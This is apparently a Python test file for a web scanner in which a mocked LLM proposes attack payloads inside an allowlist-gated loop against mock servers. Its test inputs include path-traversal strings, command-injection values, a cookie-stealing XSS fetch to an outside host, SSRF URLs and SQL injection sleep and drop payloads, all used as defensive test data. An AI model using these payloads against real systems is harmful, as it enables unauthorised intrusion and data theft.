"""공용 LLM 공격 루프(llm_assist.attack_loop)와 점검별 허용 목록 테스트.

실제 LLM 없이 '정해진 답'을 회차마다 돌려주는 가짜 provider 로 확인한다.

핵심 보증
  - 되먹임: 한 회차의 실패 이유·시도 목록이 다음 회차 프롬프트에 들어간다
  - 예산: 회차·요청 상한을 넘으면 멈춘다
  - 허용 목록을 벗어난 제안은 아예 보내지 않는다 (안전)
  - provider 가 없거나 꺼져 있으면 아무것도 안 한다
  - FD 는 '우리가 아는 읽기 전용 파일', SF 는 '우리 리스너' 만 가리킬 때 통과
  - 점검(FD)에 붙여, 규칙이 다 막힌 서버에서 LLM 제안이 여러 회차 끝에 탐지로 이어진다
"""

import re
import time

import httpx
import pytest

from scanner.config import load_config
from scanner.crawler import Crawler
from scanner.http_client import ScopedClient
from scanner.verify import Context, Engine
from scanner.verify import llm_assist
from scanner.verify.checks.fd import PathTraversal
from scanner.verify.checks.sqli import SQLInjection
from scanner.verify.checks.xss import ReflectedXSS


class SeqProvider:
    """회차마다 다른 답을 돌려주는 가짜 LLM. 답이 떨어지면 마지막 답을 계속 준다."""
    name = "fake"
    disabled = False

    def __init__(self, *answers):
        self.answers = list(answers)
        self.calls = 0
        self.prompts = []

    def ask(self, prompt):
        self.prompts.append(prompt)
        ans = self.answers[min(self.calls, len(self.answers) - 1)]
        self.calls += 1
        return ans


class Disabled:
    name = "fake"
    disabled = True

    def ask(self, prompt):
        raise AssertionError("꺼진 provider 는 부르면 안 된다")


class NoneName:
    name = "none"
    disabled = False

    def ask(self, prompt):
        raise AssertionError("name=none 은 부르면 안 된다")


def _ctx(provider):
    return Context(client=None, provider=provider)


def _camp(attempt=None, is_safe=None):
    return llm_assist.Campaign(
        goal="g", rules="r",
        is_safe=is_safe or (lambda c: c.startswith("ok")),
        attempt=attempt or (lambda c: llm_assist.Attempt(feedback="효과 없음")),
    )


# ── 공용 루프: 되먹임 ──────────────────────────────────

def test_loop_feeds_failure_into_next_round():
    # 1회차: 안전하지만 오라클이 실패. 2회차: 승리 후보.
    prov = SeqProvider('["ok-first"]', '["ok-win"]')

    def attempt(c):
        return llm_assist.Attempt(finding="FOUND") if c == "ok-win" \
            else llm_assist.Attempt(feedback="필터가 지움")

    out = llm_assist.attack_loop(_ctx(prov), _camp(attempt), param="p")
    assert out == "FOUND"
    assert prov.calls == 2
    # 1회차 실패 이유와 시도 목록이 2회차 프롬프트에 되먹여진다
    assert "필터가 지움" in prov.prompts[1]
    assert "ok-first" in prov.prompts[1]


def test_loop_drops_unsafe_and_reports_in_feedback():
    prov = SeqProvider('["bad1", "bad2"]')   # is_safe(=startswith ok) 전부 실패
    out = llm_assist.attack_loop(_ctx(prov), _camp(), param="p", max_rounds=2)
    assert out is None
    assert prov.calls == 2                     # 후보가 없어도 다음 회차를 돈다
    assert "버려졌" in prov.prompts[1]          # 버려졌다는 사실이 되먹여진다


def test_loop_stops_at_request_budget():
    prov = SeqProvider('["ok1", "ok2", "ok3"]')
    sent = []
    out = llm_assist.attack_loop(
        _ctx(prov), _camp(lambda c: (sent.append(c), llm_assist.Attempt(feedback="x"))[1]),
        param="p", max_candidates=4, request_budget=2, max_rounds=1)
    assert out is None
    assert len(sent) == 2                       # 예산 2개까지만 보냄


def test_loop_stops_at_round_budget():
    prov = SeqProvider('["ok-a"]')              # 매번 같은 답, 영영 실패
    out = llm_assist.attack_loop(_ctx(prov), _camp(), param="p", max_rounds=3)
    assert out is None
    # ok-a 는 1회차에 history 에 들어가 2회차부터는 중복 제거됨 → 이후엔 후보 없음
    assert prov.calls == 3


@pytest.mark.parametrize("provider", [None, Disabled(), NoneName()])
def test_loop_skips_when_unusable(provider):
    assert llm_assist.attack_loop(_ctx(provider), _camp(), param="p") is None


# ── 진단 기록: "제안을 한 건도 못 보냄" 이 왜인지 ctx.trail 에 남는지 ──
# (노트북 실측에서 CI exec 가 왜 LLM 후보를 0건 보냈는지 알 길이 없어 추가함)

def test_loop_logs_dropped_candidates():
    ctx = _ctx(SeqProvider('["bad1", "bad2"]'))
    llm_assist.attack_loop(ctx, _camp(), param="p", max_rounds=1)
    logs = [t["values"] for t in ctx.trail if t["family"] == "LLM 추론"]
    assert len(logs) == 1
    assert "버림" in logs[0]["결과"] and "2" in logs[0]["결과"]


def test_loop_logs_sent_count():
    ctx = _ctx(SeqProvider('["ok1", "ok2"]'))
    llm_assist.attack_loop(ctx, _camp(), param="p", max_rounds=1)
    logs = [t["values"] for t in ctx.trail if t["family"] == "LLM 추론"]
    assert len(logs) == 1
    assert "제안 2건 전송" in logs[0]["결과"]


def test_loop_logs_no_answer():
    class EmptyAnswer(SeqProvider):
        def ask(self, prompt):
            self.calls += 1
            return None
    ctx = _ctx(EmptyAnswer())
    llm_assist.attack_loop(ctx, _camp(), param="p", max_rounds=2)
    logs = [t["values"] for t in ctx.trail if t["family"] == "LLM 추론"]
    assert len(logs) == 1                       # 응답 없으면 바로 멈춤(회차를 더 안 돎)
    assert "응답 없음" in logs[0]["결과"]


# ── 허용 목록: FD(경로) ────────────────────────────────

def test_path_allowlist_accepts_safe_traversal():
    for v in ["../../../../etc/passwd", "....//....//etc/passwd",
              "%2e%2e%2fetc%2fpasswd", "file/../../etc/passwd",
              "..\\..\\windows\\win.ini", "/etc/passwd", "../etc/passwd%00"]:
        assert llm_assist.path_points_to_known_file(v), v


def test_path_allowlist_rejects_commands_and_unknown_files():
    for v in ["; cat /etc/passwd", "../etc/shadow", "../../etc/passwd && id",
              "../../etc/ passwd", "http://evil/x", "`id`/etc/passwd", ""]:
        assert not llm_assist.path_points_to_known_file(v), v


# ── 허용 목록: SF(SSRF) ────────────────────────────────

def test_ssrf_allowlist_accepts_only_listener():
    H, P, T = "127.0.0.1", 8765, "wsoob:wsabc"
    for v in [f"http://127.0.0.1:{P}/{T}",
              f"http://lab.local@127.0.0.1:{P}/{T}/2",   # @ 우회 — 실제 접속은 리스너
              f"http://2130706433:{P}/{T}",               # 10진수 IP = 127.0.0.1
              f"https://127.0.0.1:{P}/{T}"]:
        assert llm_assist.ssrf_targets_listener(v, H, P, T), v


def test_ssrf_allowlist_rejects_internal_and_elsewhere():
    H, P, T = "127.0.0.1", 8765, "wsoob:wsabc"
    for v in [f"http://127.0.0.1:{P}/other",             # 토큰 없음
              f"http://127.0.0.1:{P + 1}/{T}",            # 포트 다름
              f"http://127.0.0.1/{T}",                    # 포트 생략
              f"http://169.254.169.254:{P}/{T}",          # 내부망 메타데이터
              f"http://evil.com:{P}/{T}",                 # 다른 도메인
              f"ftp://127.0.0.1:{P}/{T}",                 # 스킴
              f"http://127.0.0.1:{P}@evil.com:{P}/{T}",   # 실제 접속은 evil.com
              ""]:
        assert not llm_assist.ssrf_targets_listener(v, H, P, T), v


# ── 통합: FD 점검이 루프를 써서 여러 회차 끝에 탐지 ──────
# 가짜 서버: '../' 깊이가 10 이상이어야만 passwd 를 내준다.
#   규칙 변형(PAYLOADS)은 깊이 8 → 전부 막힘. LLM 이 더 깊은 경로를 제안해야 탐지.

PASSWD = "root:x:0:0:root:/root:/bin/bash\n"


def _fd_handler(req: httpx.Request) -> httpx.Response:
    if req.url.path == "/":
        return httpx.Response(200, html='<a href="/dl?file=report.pdf">dl</a>')
    if req.url.path == "/dl":
        f = req.url.params.get("file", "").replace("\\", "/")
        if f.count("../") >= 10 and f.endswith("etc/passwd"):
            return httpx.Response(200, text=PASSWD)
        return httpx.Response(200, html="<p>report.pdf 내용</p>")
    return httpx.Response(404)


def _run_fd(tmp_path, provider):
    p = tmp_path / "scope.yaml"
    p.write_text("targets: [http://lab.test/]\nallowed_hosts: [lab.test]\nmax_requests_per_second: 1000\n",
                 encoding="utf-8")
    cfg = load_config(p)
    client = ScopedClient(cfg, transport=httpx.MockTransport(_fd_handler))
    endpoints = Crawler(client).crawl()
    plans = [[{"name": pr.name, "type": "file", "by": "test", "checks": [{"code": "FD"}]}
              for pr in ep.params] for ep in endpoints]
    ctx = Context(client=client, observed=list(client.observed), provider=provider)
    return Engine([PathTraversal()], ctx).run(endpoints, plans)


def test_fd_rules_only_miss_deep_filter(tmp_path):
    result = _run_fd(tmp_path, provider=None)       # 규칙(깊이 8)만 → 미탐
    assert result.findings == []


def test_fd_llm_loop_finds_after_feedback(tmp_path):
    # 1회차: 깊이 9(아직 부족) → 실패. 2회차: 깊이 12 → 탐지.
    shallow = "../" * 9 + "etc/passwd"
    deep = "../" * 12 + "etc/passwd"
    provider = SeqProvider(f'["{shallow}"]', f'["{deep}"]')
    result = _run_fd(tmp_path, provider)
    assert len(result.findings) == 1
    assert "passwd" in result.findings[0].title
    assert "제안: LLM" in result.findings[0].evidence
    assert provider.calls == 2                       # 되먹임 끝에 2회차에서 성공
    assert result.errors == []


# ── 허용 목록: XS(XSS 벡터) ───────────────────────────

def test_xss_vector_allowlist_accepts_marker_only():
    for v in ["<img src=x onerror={FN}>", "<svg onload={FN}>",
              "'><script>{FN}</script>", "<details open ontoggle={FN}>",
              '"><body onload={FN}>']:
        assert llm_assist.xss_vector_safe(v), v


def test_xss_vector_allowlist_rejects_other_calls_and_exfil():
    for v in ["<img src=x onerror=alert({FN})>",                       # 다른 함수 호출
              "<script>fetch('http://e/'+document.cookie);{FN}</script>",  # 유출
              "<img onerror=alert(1)>",                                 # {FN} 없음
              '<a href="http://evil">{FN}</a>',                         # 외부 주소
              "<img src=x onerror={FN};eval(1)>",                       # eval
              "<x onclick={FN}>" + "A" * 200]:                          # 너무 긺
        assert not llm_assist.xss_vector_safe(v), v


# ── 허용 목록: SI(SQL 시간 지연) ──────────────────────

def test_sql_delay_allowlist_accepts_sleep_only():
    for t in ["' and sleep({d})-- ", "1) or pg_sleep({d})-- ",
              '" or sleep({d})#', "' waitfor delay '0:0:{d}'-- "]:
        assert llm_assist.sql_delay_template_safe(t), t
    assert llm_assist.sql_delay_value_safe("' and sleep(5)-- ")


def test_sql_delay_allowlist_rejects_read_write_and_stacked():
    for t in ["'; drop table users-- ",                 # {d} 없음·스택
              "' union select sleep({d})-- ",            # union·select
              "' and updatexml(1,sleep({d}),3)-- ",      # updatexml
              "' and sleep({d}); drop-- "]:              # 세미콜론(스택)
        assert not llm_assist.sql_delay_template_safe(t), t


# ── 통합: XS 브라우저 실행 루프(가짜 브라우저) ──────────
# 가짜 브라우저는 응답에 'ontoggle=' + 마커 함수가 있을 때만 '실행됨' 으로 본다.
#   규칙 벡터(onerror·onload)는 실행 안 됨 → LLM 이 ontoggle 벡터를 제안해야 proven.

class FakeBrowser:
    def executes(self, url, body, headers, marker_fn):
        return "ontoggle=" in body and marker_fn in body


def _xss_handler(req: httpx.Request) -> httpx.Response:
    if req.url.path == "/":
        return httpx.Response(200, html='<a href="/echo?q=a">echo</a>')
    if req.url.path == "/echo":
        return httpx.Response(200, html=f"<p>검색어: {req.url.params.get('q', '')}</p>")  # 그대로 반사
    return httpx.Response(404)


def _run_xss(tmp_path, provider):
    p = tmp_path / "scope.yaml"
    p.write_text("targets: [http://lab.test/]\nallowed_hosts: [lab.test]\nmax_requests_per_second: 1000\n",
                 encoding="utf-8")
    cfg = load_config(p)
    client = ScopedClient(cfg, transport=httpx.MockTransport(_xss_handler))
    endpoints = Crawler(client).crawl()
    plans = [[{"name": pr.name, "type": "other", "by": "test", "checks": [{"code": "XS"}]}
              for pr in ep.params] for ep in endpoints]
    ctx = Context(client=client, observed=list(client.observed), provider=provider, browser=FakeBrowser())
    return Engine([ReflectedXSS()], ctx).run(endpoints, plans)


def test_xss_browser_loop_proves_after_feedback(tmp_path):
    # 1회차: onstart(가짜 브라우저가 실행으로 안 봄) → 실패. 2회차: ontoggle → 실행 증명.
    provider = SeqProvider('["<marquee onstart={FN}>"]', '["<details open ontoggle={FN}>"]')
    result = _run_xss(tmp_path, provider)
    xs = next(f for f in result.findings if f.code == "XS")
    assert xs.grade == "proven" and xs.proof_kind == "exec"
    assert "LLM 우회" in xs.evidence
    assert provider.calls == 2
    assert result.errors == []


def test_xss_stays_signal_without_provider(tmp_path):
    # provider 없음 → 규칙 벡터만, 가짜 브라우저가 실행 안 봄 → 신호
    result = _run_xss(tmp_path, provider=None)
    xs = next(f for f in result.findings if f.code == "XS")
    assert xs.grade == "signal"


# ── 통합: SI 시간 기반 블라인드 (실제 지연 서버) ────
# 서버는 id 를 비추지도·에러도·불리언 차이도 안 낸다(에러·불리언 규칙 전부 미탐).
# trigger 정규식에 맞는 입력이 오면 그 안의 숫자만큼 지연한다.
#   - 규칙 서버: "1 and sleep(N)" (숫자형 고정 접미사)에 반응
#   - 필터 서버: 고정 접미사 4개는 모두 무시, "1) or sleep(N)" 같은 다른 모양에만 반응 → LLM 루프 필요

RULE_TRIGGER = r"^1 and sleep\(([\d.]+)\)-- $"
FILTER_TRIGGER = r"^1\) or sleep\(([\d.]+)\)-- $"


def _si_handler(trigger):
    def handler(req: httpx.Request) -> httpx.Response:
        if req.url.path == "/":
            return httpx.Response(200, html='<a href="/q?id=1">q</a>')
        if req.url.path == "/q":
            m = re.search(trigger, req.url.params.get("id", ""))
            if m:
                time.sleep(float(m.group(1)))
            return httpx.Response(200, html="<p>결과 목록</p>")   # 입력을 비추지 않음
        return httpx.Response(404)
    return handler


def _run_si(tmp_path, provider, trigger):
    p = tmp_path / "scope.yaml"
    p.write_text("targets: [http://lab.test/]\nallowed_hosts: [lab.test]\nmax_requests_per_second: 1000\n",
                 encoding="utf-8")
    cfg = load_config(p)
    client = ScopedClient(cfg, transport=httpx.MockTransport(_si_handler(trigger)))
    endpoints = Crawler(client).crawl()
    plans = [[{"name": pr.name, "type": "id", "by": "test", "checks": [{"code": "SI"}]}
              for pr in ep.params] for ep in endpoints]
    ctx = Context(client=client, observed=list(client.observed), provider=provider)
    return Engine([SQLInjection(delays=(0.4, 0.8))], ctx).run(endpoints, plans)


def test_si_fixed_templates_are_safe():
    # 고정 접미사 4개가 전부 보내기 직전 관문을 통과해야 한다 (안 그러면 UnsafeRequest)
    from scanner.verify import llm_assist
    from scanner.verify.checks.sqli import SQL_DELAY_TEMPLATES
    for tpl in SQL_DELAY_TEMPLATES:
        assert llm_assist.sql_delay_value_safe(llm_assist.fill_delay(tpl, 3))


def test_si_rules_only_finds_time_blind(tmp_path):
    # provider 없음(--no-llm) 이어도 규칙 고정 접미사로 시간 기반 블라인드를 잡는다
    result = _run_si(tmp_path, provider=None, trigger=RULE_TRIGGER)
    si = next(f for f in result.findings if f.code == "SI")
    assert si.grade == "proven" and si.proof_kind == "timing"
    assert "시간 기반" in si.title and "제안: 규칙" in si.evidence
    assert result.errors == []


def test_si_rules_only_miss_filtered_blind(tmp_path):
    # 고정 접미사가 다 막힌 서버는 규칙만으로는 미탐 (LLM 루프가 필요한 경우)
    result = _run_si(tmp_path, provider=None, trigger=FILTER_TRIGGER)
    assert [f for f in result.findings if f.code == "SI"] == []


def test_si_time_based_loop_finds(tmp_path):
    # 고정 접미사가 다 막혀도 LLM 이 다른 모양을 제안하면 같은 지연 오라클로 잡는다
    provider = SeqProvider('["1) or sleep({d})-- "]')
    result = _run_si(tmp_path, provider, trigger=FILTER_TRIGGER)
    si = next(f for f in result.findings if f.code == "SI")
    assert si.grade == "proven" and si.proof_kind == "timing"
    assert "시간 기반" in si.title and "제안: LLM" in si.evidence
    assert result.errors == []
